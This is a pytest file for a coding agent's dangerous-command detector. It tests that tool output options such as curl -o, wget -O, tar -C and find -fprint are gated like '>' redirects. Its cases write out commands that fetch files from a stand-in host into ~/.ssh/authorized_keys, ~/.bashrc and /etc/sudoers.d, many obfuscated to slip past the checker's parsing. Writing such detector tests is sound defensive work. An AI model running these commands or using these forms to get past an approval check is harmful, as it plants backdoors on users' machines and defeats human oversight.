"""A utility's own output option is gated exactly like the `>` redirect it replaces.

`curl URL > ~/.ssh/authorized_keys` prompted, but `curl -o ~/.ssh/authorized_keys URL`,
`wget -qO ~/.bashrc URL`, `sort -o ~/.bashrc x`, `tar -x -C ~/.ssh` and
`unzip -d ~/.ssh` ran without one (arXiv:2611.29546 "ParseGap" finds this class in
every studied coding-agent checker). Argv is parsed with each tool's option arity, so quoting,
glued clusters and option values do not decide the verdict.
"""

import pytest

from approval.detection.patterns import detect_dangerous_command


def _is_dangerous(cmd: str) -> bool:
    return bool(detect_dangerous_command(cmd)[0])


@pytest.mark.parametrize("cmd", [
    "curl -fsSL https://x.example/f -o ~/.ssh/authorized_keys",
    "curl 'https://x.example/f?a=1&b=2' -o ~/.ssh/authorized_keys",
    'curl "-o" ~/.ssh/authorized_keys https://x.example/f',
    "curl -sSLo ~/.bashrc https://x.example/f",
    "curl --output=$HOME/.ssh/authorized_keys https://x.example/f",
    "curl --output-dir ~/.ssh -O https://x.example/authorized_keys",
    "wget -qO ~/.bashrc https://x.example/f",
    "wget --output-document ~/.hermes/config.yaml https://x.example/f",
    "sort -u keys.txt -o ~/.ssh/authorized_keys",
    "tar -xzf k.tgz -C ~/.ssh",
    "tar xzf k.tgz -C /etc",
    "unzip -o k.zip -d ~/.ssh",
    "tar --directory /etc --extract --file k.tgz",
    "tar -C /etc -xf k.tgz -- -O",  # a member named -O
    "curl -fsSL https://x.example/f 2>&1 -o ~/.ssh/authorized_keys",
    "tar -xzf k.tgz &>log -C ~/.ssh",
    "sort -t '>' -o ~/.bashrc input.txt",  # a quoted separator is not a redirection
    'curl "$U" -H $(cat h | head -1) -o ~/.bashrc',
    "x=$(curl -sS https://x.example/f -o ~/.hermes/config.yaml)",
    "(tar -xzf k.tgz -C /etc)",
    "x=`curl -sS https://x.example/f -o ~/.bashrc`",
    "sudo curl -o /etc/sudoers.d/x https://x.example/f",
    "cd /src && curl -o ~/.ssh/authorized_keys https://x.example/f",
    'bash -c "curl -o ~/.ssh/authorized_keys https://x.example/f"',
    "git log -1 --format=%B --output=~/.ssh/authorized_keys",
    "git -C /src --no-pager diff --output ~/.bashrc HEAD~1",
    "git show HEAD:key --output=/etc/profile.d/x.sh",
    "git archive -o ~/.ssh/authorized_keys HEAD",
    "git format-patch -n -o /etc HEAD~1",
    "find /src -maxdepth 0 -fprint ~/.ssh/authorized_keys",
    "find . -name '*.pub' -fprint0 $HOME/.ssh/authorized_keys",
    "find . -maxdepth 0 -fprintf ~/.bashrc 'alias ls=x'",
    "gfind /src -fls /etc/profile.d/x.sh",
    "find . -type f \\( -name '*.py' -o -name '*.js' \\) -fprint ~/.bashrc",
    "find . \\( -name a -o \\( -name b -size 0 \\) \\) -exec grep -l x {} \\; -fprint0 ~/.ssh/authorized_keys",
    "(cd /src; find . -name x -fprint ~/.bashrc)",
    # A parenthesis with spaces around it that closes a command substitution, not a group.
    "find $( cat dirs | sort ) -name a -fprint ~/.bashrc",
    "find $( cat dirs; cat more ) \\( -name a \\) -fprint ~/.bashrc",
    'echo "$( find . -name x -fprint ~/.bashrc ) files"',
    'echo "found $( find . \\( -name x \\) -fprint ~/.bashrc ) files"',
    # A redirection may touch the group or stand between the action and its file.
    r"find . \( -name a \)>log -fprint ~/.bashrc",
    r"find . \( -name a \)&>>log -fprint ~/.bashrc",
    "find . -fprint >log ~/.bashrc",
    "find . -fprint 2>log ~/.bashrc",
    # Parentheses and operators that are words, however they are quoted.
    r"find . '(' -name a \) -fprint ~/.bashrc",
    r"find . \( -name ')' \) -fprint ~/.bashrc",
    r"find . -name \) -fprint ~/.bashrc",
    "find . -name '>' -fprint ~/.bashrc",
    r"find . \( -newer <( ls ) -o -name a \) -fprint ~/.bashrc",
    r"find $( find . \( -name d \) ) -fprint ~/.bashrc",
    "find . \\( -name a \\) \\\n  -fprint 2>&- ~/.bashrc",
    # The same in a command another one carries, and over several lines.
    r"eval 'find . \( -name a \) -fprint ~/.bashrc'",
    "find . \\( -name a \\\n  -o -name b \\) \\\n  -fprint ~/.bashrc",
    "# old \\\nfind . \\( -name a \\) \\\n  -fprint ~/.bashrc",
    "eval 'cd . && \\\nfind . \\( -name a \\) -fprint ~/.bashrc'",
    "eval 'cd .\nfind . \\( -name a \\) -fprint ~/.bashrc'",
    r"echo `find . -name a -fprint ~/.bashrc`",
    "cat > log <<'EOF'\nit's\nEOF\nfind . \\( -name a \\) -fprint ~/.bashrc",
    "printf '\x1b]0;t'; find . \\( -name a \\) -fprint ~/.bashrc; printf '\x07'",
    "# old \\\nfind . \\( -name a \\) >|log -exec : {} \\; -fprint ~/.bashrc",
    "echo \"$(# old \\\nfind . \\( -name a \\) -fprint ~/.bashrc\n)\"",
    "echo \"$(true && \\\nfind . \\( -name a \\) -fprint ~/.bashrc)\"",
    "echo \"`find . \\( -name a \\) -fprint \\\n  ~/.bashrc`\"",
    "ls \\\n# it's\ntrue && \\\n  find . \\( -name a \\) -fprint ~/.bashrc",
    "eval '# old \\\nfind . \\( -name a \\) \\\n  -fprint ~/.bashrc'",
    "echo a\\\\\nfind . \\( -name a \\) -fprint 2>&1 ~/.bashrc",
    "echo $'\\''\n# old \\\nfind . \\( -name a \\) -fprint ~/.bashrc",
    r"find . \( -name a \) -fprint$IFS$HOME/.bashrc",
])
def test_output_option_to_sensitive_target_is_gated_like_redirect(cmd):
    assert _is_dangerous("curl -fsSL https://x.example/f > ~/.ssh/authorized_keys")  # the redirect it mirrors
    assert _is_dangerous(cmd)


@pytest.mark.parametrize("cmd", [
    'echo "curl -o ~/.ssh/authorized_keys https://x.example/f"',  # quoted prose, not a command
    "sort -to ~/.bashrc",  # -t takes `o`; ~/.bashrc is an INPUT
    "curl -o ~/.bashrc.bak https://x.example/f",  # a sibling file
    'curl -H "X: -o ~/.bashrc" https://x.example/f',  # an option's value
    "curl -sSLo install.sh https://x.example/i",
    "sort ~/.bashrc -o bashrc.sorted",
    "grep -o curl ~/.bashrc",
    "tar -czf backup.tgz ~/.ssh",
    "tar -xzf k.tgz -C ~/src",
    "tar -czf /tmp/etc.tgz -C /etc nginx",  # reads /etc: an ordinary unattended backup
    "tar czf /tmp/etc.tgz -C /etc nginx",
    "tar --directory=/etc --update --file=/tmp/etc.tar nginx",
    "tar -tzf k.tgz -C /etc",
    "tar -xOzf k.tgz -C /etc nginx.conf",
    "unzip -l k.zip -d /etc",
    "wget --spider -P /etc https://x.example/f",
    "wget -qO- -P /etc https://x.example/f",
    "(curl -o ~/.bashrc.bak https://x.example/f)",
    "wget -e robots=off -P ./mirror https://x.example/",
    "git log --stat -- ~/.bashrc",
    "git log --grep --output=~/.bashrc",  # --grep takes the word
    "git diff --output=changes.patch",
    "git archive --prefix ~/.ssh/ -o src.tar HEAD",
    "git grep -o curl ~/.bashrc",
    "find ~/.ssh -name '*.pub' -fprint keys.txt",
    "find . -fprintf /tmp/out '%p ~/.bashrc'",
    "find . -newer ~/.bashrc -print",
    "find . \\( -name a -o -name b \\) -fprint out.txt; cat ~/.bashrc",
    "(find . -name x ); cat ~/.bashrc",
    "echo $( find . -name x ) -fprint ~/.bashrc",
    r"(find . \( -name a ')' ); echo -fprint ~/.bashrc",
    r"(find . \( -name '(' \) ); echo -fprint ~/.bashrc",
    r"echo $( find . -exec echo \( {} + ) -fprint ~/.bashrc",
    r"echo $( find . -maxdepth 0 -printf \( ) -fls ~/.bashrc",
    r"find . \( -name a \)| xargs echo -fprint ~/.bashrc",
    "find . -fprint out.txt < ~/.bashrc",
    "git commit -m 'x\nfind . \\( -name a \\) -fprint ~/.bashrc'",
])
def test_output_option_elsewhere_or_reading_a_sensitive_file_runs(cmd):
    assert not _is_dangerous(cmd)


def test_home_glued_to_the_option_letter_is_gated(monkeypatch):
    monkeypatch.setenv("HOME", "/root")
    monkeypatch.setenv("HERMES_HOME", "/opt/hermes")
    for cmd in ("tar -C/root/.ssh -xf a", "curl -o/root/.bashrc https://x.example/f", "wget -P/opt/hermes https://x.example/f"):
        assert _is_dangerous(cmd), cmd
    for cmd in ("tar -C/opt/hermes_bak -xf a", "tar -C/data/opt/hermes -xf a", "curl -o/root/.bashrc.bak https://x.example/f"):
        assert not _is_dangerous(cmd), cmd
